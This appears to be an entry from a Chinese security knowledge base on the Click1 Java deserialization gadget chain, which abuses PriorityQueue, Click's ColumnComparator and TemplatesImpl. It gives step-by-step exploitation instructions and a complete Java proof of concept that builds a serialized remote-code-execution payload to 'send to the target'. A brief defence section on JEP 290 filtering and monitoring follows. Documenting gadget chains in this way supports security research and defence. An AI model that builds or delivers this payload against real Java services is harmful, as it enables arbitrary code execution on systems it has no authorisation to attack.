---
id: web-java-deser-click1-columncomparator-priorityqueue-templatesimpl
title: Click1 链：PriorityQueue + Click Column$ColumnComparator 反射 getter 触发 TemplatesImpl
type: scenario
domain: web
path: web/java/deserialization/comparator
technique: click1-columncomparator-priorityqueue-templatesimpl
tags:
- java
- deserialization
- gadget
- click
- click-nodeps
- priorityqueue
- comparator
- templatesimpl
- ysoserial
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V912
  verified_at: '2026-11-17T16:27:52+08:00'
  notes: 已对照原文与配图核对：click-nodeps-2.3.0 仅为原文 PoC 依赖版本，非受影响区间，已 clear affected_versions；链调用次序（PriorityQueue.readObject→heapify→siftDownUsingComparator→Column$ColumnComparator.compare→PropertyUtils getter→TemplatesImpl.getOutputProperties）与原文一致；dedup_review 成立（与 CC4 的 TransformingComparator、CB1 的 BeanComparator 组件不同）；未实测复现
url: /docs/web/java/deserialization/comparator/web-java-deser-click1-columncomparator-priorityqueue-templatesimpl/
draft: false
kb_aliases:
- Click1
- click-nodeps 链
- ColumnComparator 链
- ysoserial Click1
---

## 一句话结论

当目标 classpath 存在 Click 框架的 click-nodeps（原文依赖 2.3.0）并存在 Java 原生反序列化入口时，构造 `PriorityQueue` 且比较器为 `org.apache.click.control.Column$ColumnComparator`，其 `compare()` 会按 Column 名称反射调用元素的 getter；把名称设为 `outputProperties`、元素设为 `TemplatesImpl`，即可在反序列化重建堆时触发 `TemplatesImpl.getOutputProperties()` 加载恶意字节码执行任意代码（ysoserial 的 Click1 链，与 CommonsBeanutils1 同构但换用 Click 组件实现 getter 调用）。

## 原理

- Click1 与 CommonsBeanutils1 的核心差异只在"如何调用到目标的 getter"：CB1 用 `BeanComparator` + `PropertyUtils.getProperty`，Click1 用 Click 的 `Column$ColumnComparator` + Click 自带的 `PropertyUtils`。
- `Column` 持有 `name`、`table` 两个字段，`column.getComparator()` 返回内部类 `ColumnComparator`（实现了 `Comparator` 与 `Serializable`）；其 `compare(row1, row2)` 先调用 `column.getTable().isSortedAscending()`（因此必须 `setTable(new Table())`，否则反序列化时空指针），再对两个元素分别执行 `column.getProperty(row)`。
- `Column.getProperty(row)` 用 `getName()` 取属性名 → `PropertyUtils.getValue(row, name, methodCache)` → `getObjectPropertyValue(source, name, cache)`，后者执行 `source.getClass().getMethod(ClickUtils.toGetterName(name))` 后 `invoke(source)`。`toGetterName("outputProperties")` 即 `getOutputProperties`。
- 把元素换成 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 实例，反射调用链即落到 `TemplatesImpl.getOutputProperties()`：内部 `newTransformer().getOutputProperties()` → `newTransformer()` → `getTransletInstance()`（要求 `_name != null` 且 `_class == null`）→ `defineTransletClasses()` 用 `TransletClassLoader.defineClass()` 加载 `_bytecodes` 中的字节码，再 `newInstance()` 实例化，静态初始化块执行任意代码。`defineTransletClasses()` 中调用 `_tfactory.getExternalExtensionsMap()`，故 `_tfactory` 需传入 `TransformerFactoryImpl`。
- 触发点是 `PriorityQueue.readObject()`：读入元素后调用 `heapify()` → `siftDown()` → `siftDownUsingComparator()`，在 `size >= 2` 时对元素执行 `comparator.compare(c, queue[right])`，从而执行上述链。
- 构造期的技巧：`PriorityQueue.add()` 在元素入队时就会调用比较器，而 `BigInteger` 与 `TemplatesImpl` 之间不可比较。作者先用 `new Column("lowestSetBit")` 使比较器实际调用 `BigInteger.getLowestSetBit()` 完成两次 `add(new BigInteger("1"))` 的排序；随后把 Column 的 `name` 用反射改成 `outputProperties`，并把 `PriorityQueue` 内部数组 `queue` 整体替换为 `{templates, templates}`。这样序列化前队列合法、反序列化时比较的却是 TemplatesImpl，绕过了"入队元素必须可比较"的限制。
- 序列化后 Column 的 `name`/`table`、比较器、内部数组都会被一并写出；目标端 `readObject()` 重建堆即触发，无需其他入口交互。

## 触发条件

- classpath 含 click-nodeps（原文验证 2.3.0；还应含其 servlet-api 依赖以满足 Table 类加载）。
- 目标为 JDK 8 等可访问内部 Xalan `TemplatesImpl` 的环境；JDK 17+ 模块封装后该 sink 需外部 Xalan 或改换其它 sink。
- 存在未做序列化过滤（JEP 290 / 类白名单）的 Java 原生反序列化入口。
- 攻击方能生成继承 `AbstractTranslet` 的恶意字节码。

## 利用步骤

1. 编译继承 `AbstractTranslet` 的恶意类（静态块执行命令），取其 class 字节码。
2. 构造 `TemplatesImpl`，反射设置 `_bytecodes`、`_name`、`_tfactory = new TransformerFactoryImpl()`。
3. `new Column("lowestSetBit")` 并 `setTable(new Table())`，取 `column.getComparator()` 构造 `PriorityQueue`。
4. 向队列 `add` 两个 `BigInteger` 使堆建立完成；再反射把 `column.name` 改为 `outputProperties`，把队列内部数组改为 `{templates, templates}`。
5. 序列化 `PriorityQueue`，投递到目标反序列化入口，目标端 `readObject → heapify → siftDownUsingComparator → ColumnComparator.compare` 触发 RCE。

## PoC

```java
import com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl;
import com.sun.org.apache.xalan.internal.xsltc.trax.TransformerFactoryImpl;
import org.apache.click.control.Column;
import org.apache.click.control.Table;

import java.io.*;
import java.lang.reflect.Field;
import java.math.BigInteger;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.Comparator;
import java.util.PriorityQueue;

public class Click1 {
    public static void main(String[] args) throws Exception {
        byte[] code = Files.readAllBytes(Paths.get("Evil.class"));
        TemplatesImpl templates = new TemplatesImpl();
        setField(templates, "_bytecodes", new byte[][]{code});
        setField(templates, "_name", "TemplatesImpl");
        setField(templates, "_tfactory", new TransformerFactoryImpl());

        Column column = new Column("lowestSetBit");
        column.setTable(new Table());
        Comparator comparator = column.getComparator();

        PriorityQueue<Object> queue = new PriorityQueue<>(2, comparator);
        queue.add(new BigInteger("1"));
        queue.add(new BigInteger("1"));

        column.setName("outputProperties");
        setField(queue, "queue", new Object[]{templates, templates});

        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        try (ObjectOutputStream oos = new ObjectOutputStream(bos)) {
            oos.writeObject(queue);
        }
        // 发送 bos.toByteArray() 到目标反序列化入口
    }

    static void setField(Object o, String name, Object v) throws Exception {
        Field f = o.getClass().getDeclaredField(name);
        f.setAccessible(true);
        f.set(o, v);
    }
}
```

```text
# 反序列化调用链：
# PriorityQueue.readObject()
#   -> heapify() -> siftDown() -> siftDownUsingComparator()
#     -> Column$ColumnComparator.compare()
#       -> Column.getProperty(row)            # name = outputProperties
#         -> PropertyUtils.getValue()
#           -> getObjectPropertyValue()
#             -> source.getClass().getMethod("getOutputProperties").invoke(source)
#               -> TemplatesImpl.getOutputProperties()
#                 -> newTransformer() -> getTransletInstance()
#                   -> defineTransletClasses() -> TransletClassLoader.defineClass()
#                     -> 恶意类 newInstance()（静态块执行）
```

## 变体与关联

- 与 [[web-java-deser-commonsbeanutils-cb1-beancomparator-priorityqueue]] 同构：同为 `PriorityQueue + Comparator 反射 getter → TemplatesImpl`，区别是 getter 调用组件由 commons-beanutils 换成 click-nodeps 的 `Column$ColumnComparator`，适用于目标 classpath 只有 Click 而无 CommonsBeanutils 的场景；两者都要求 JDK 内部 `TemplatesImpl` 可用。
- 与 [[web-java-deser-commonscollections-cc4-priorityqueue-templatesimpl]]（CC4）对比：入口同为 `PriorityQueue`，但 CC4 用 `TransformingComparator` 直接变换出 `TemplatesImpl` 调用链，Click1 需要通过属性名反射 getter。
- 该链在 ysoserial 中的 payload 名为 `Click1`，作者无需重新编译 ysoserial 也可按上文独立构造。

## 检测与防御

- 对 Java 原生反序列化入口启用 JEP 290 `ObjectInputFilter` 或类白名单，拦截 `PriorityQueue`、`org.apache.click.control.Column`、`com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl` 等危险类型组合。
- 升级/移除 click-nodeps 等非必要旧组件，避免将不必要的 gadget 库暴露在反序列化可达的 classpath 上。
- 升级 JDK 至 17+ 可阻断对内部 Xalan `TemplatesImpl` 的默认访问，但需同时清除其它可用 sink。
- 主机侧监控可疑 Java 进程的 `defineClass`/命令执行行为，以及反序列化流量中的 `ac ed 00 05` 序列化头。
